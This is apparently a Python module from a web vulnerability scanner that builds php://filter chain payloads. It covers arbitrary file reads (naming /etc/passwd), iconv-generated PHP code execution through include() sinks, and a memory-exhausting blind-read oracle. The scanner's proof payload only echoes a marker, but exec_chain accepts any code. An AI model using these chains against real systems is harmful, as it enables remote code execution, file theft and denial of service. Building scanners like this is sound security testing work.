"""php://filter chains.

Two things are built here, and they prove two different bugs.

`read_chain()` is the boring one: `convert.base64-encode` over a resource.  If
the response comes back carrying a base64 blob that decodes to server-side
source, the parameter is an arbitrary file read and the application's own code
is disclosed.

`exec_chain()` is the interesting one.  Chained `convert.iconv` filters can
*generate* bytes that were never in any file, so a stream of nothing can be
turned into a stream of PHP - and if the sink is `include()`, that PHP runs.
The technique is loknop's, by way of synacktiv's generator; the character
table lives in `iconvtable.py`.

What makes it the strongest proof in this tool is a property of how it is
built rather than what it does: **the marker never appears in the request**.
The payload is a list of charset names.  The string the server prints is
assembled by iconv, one character at a time, out of those names.  So a
response containing the marker cannot be a reflection of the request, cannot
be a cached copy of an earlier response, and cannot be an application echoing
a parameter - the bytes did not exist anywhere until PHP built them.

The generated code does exactly one thing: `echo` a random marker.  No
command is run, nothing is written to disk, and nothing about the target is
changed.  That is a deliberate limit, not an oversight - proving that
arbitrary PHP executes does not require running anything harmful, and a
scanner that drops a webshell to prove a point has broken the engagement it
was run under.
"""
import base64

from .iconvtable import CONVERSIONS

# php://temp is the resource of choice: it always exists, it is empty, and -
# the reason it beats /etc/passwd here - its name can carry any suffix the
# application appends.  A sink that glues ".php" onto the path still resolves
# `php://temp.php`... it does not, in fact, and that is why the suffix case
# has its own resource list below.
DEFAULT_RESOURCE = 'php://temp'


def resources_for(suffix=''):
    """Resources to hang a chain off, given what the sink appends.

    With no appended suffix, php://temp is enough.  When the application
    appends an extension the wrapper name must survive it, so the fallbacks
    are real files that exist on essentially every PHP host and whose content
    the chain will simply prepend itself to.
    """
    if not suffix:
        return [DEFAULT_RESOURCE]
    return ['php://temp', '/etc/passwd', 'index.php', '/etc/hostname']


def _b64(code):
    """Base64 of the code, without the padding the chain cannot carry."""
    return base64.b64encode(code.encode('utf-8')).decode('ascii').rstrip('=')


def exec_chain(code, resource=DEFAULT_RESOURCE):
    """A php://filter URL whose *output* is `code`.

    Raises ValueError if the code needs a base64 character the table does not
    cover, which with the full 64-entry table means never.
    """
    payload = _b64(code)
    missing = sorted(set(payload) - set(CONVERSIONS))
    if missing:
        raise ValueError('no iconv chain for base64 character(s): %s'
                         % ', '.join(missing))

    # Prime the stream with junk base64 so that a resource which is empty -
    # php://temp always is - still has whole bytes to decode at the end.
    filters = ['convert.iconv.UTF8.CSISO2022KR',
               'convert.base64-encode',
               'convert.iconv.UTF8.UTF7']

    # Built back to front: each round prepends one character of the payload,
    # then a decode/encode pair drops everything that is not valid base64,
    # then UTF7 removes any "=" the re-encode introduced (an unexpected "="
    # is the one input convert.base64-decode refuses).
    for char in reversed(payload):
        filters.append(CONVERSIONS[char])
        filters.append('convert.base64-decode')
        filters.append('convert.base64-encode')
        filters.append('convert.iconv.UTF8.UTF7')

    filters.append('convert.base64-decode')
    return 'php://filter/%s/resource=%s' % ('|'.join(filters), resource)


def echo_chain(marker, resource=DEFAULT_RESOURCE):
    """The proof payload: PHP that prints `marker` and does nothing else.

    `<?=` rather than `<?php echo` keeps the base64 short, which matters -
    every base64 character costs roughly 120 bytes of chain, so a 20-character
    program is already a 2.5 KB URL and some servers cap the request line.
    """
    return exec_chain('<?=%s;?>' % _php_string(marker), resource)


def _php_string(text):
    """A PHP single-quoted literal.  The marker is [a-z0-9] by construction,
    so this is belt-and-braces rather than load-bearing."""
    escaped = str(text).replace('\\', '\\\\').replace("'", "\\'")
    return "'%s'" % escaped


def chain_cost(marker):
    """How long the URL will be, so the engine can decide not to send it."""
    try:
        return len(echo_chain(marker))
    except ValueError:
        return 0


def read_chain(path, double=False):
    """A php://filter URL that returns `path` base64-encoded.

    `double` encodes twice.  That is not obfuscation: it is the control for
    the wrapper technique.  A response to the double chain must decode *twice*
    to reach the file, which an application that merely base64s its own output
    for unrelated reasons cannot produce.
    """
    stages = 'convert.base64-encode|convert.base64-encode' if double \
        else 'convert.base64-encode'
    return 'php://filter/%s/resource=%s' % (stages, path)


def rot13_chain(path):
    """A read chain whose output is ROT13 rather than base64.

    Same purpose as the double encode: the transformation is one the
    application has no reason to perform, so recovering the file's real
    content by undoing it is evidence the filter ran server-side.
    """
    return 'php://filter/read=string.rot13/resource=%s' % path


def rot13(text):
    out = []
    for char in str(text or ''):
        if 'a' <= char <= 'z':
            out.append(chr((ord(char) - 97 + 13) % 26 + 97))
        elif 'A' <= char <= 'Z':
            out.append(chr((ord(char) - 65 + 13) % 26 + 65))
        else:
            out.append(char)
    return ''.join(out)


# ------------------------------------------------------------ error oracle --
# The blind-read oracle from synacktiv's "file read from error-based oracle".
# Only the two halves the engine needs are here: the memory bomb and the
# dechunk test.  The engine uses it for a single, cheap question - "does the
# first byte of this file behave like a hex digit?" - because that is enough
# to confirm a read primitive on a sink that returns no content at all.
_BOMB_UNIT = 'convert.iconv.UTF8.UCS-4LE'


def bomb(rounds=15):
    """A chain that multiplies the stream until PHP runs out of memory."""
    return '|'.join([_BOMB_UNIT] * rounds)


def oracle_chain(path, prefix_filters=(), rounds=15):
    """dechunk, then the bomb.

    If the stream's first character is a hex digit, `dechunk` reads it as a
    chunked-encoding length and throws the body away, so the bomb has nothing
    to multiply and the response is normal.  If it is not a hex digit,
    dechunk passes the body through and the bomb exhausts the memory limit,
    which the server answers with a 500.  The response *status* is therefore
    a one-bit read of the file's first byte.
    """
    stages = list(prefix_filters) + ['dechunk', bomb(rounds)]
    return 'php://filter/%s/resource=%s' % ('|'.join(stages), path)

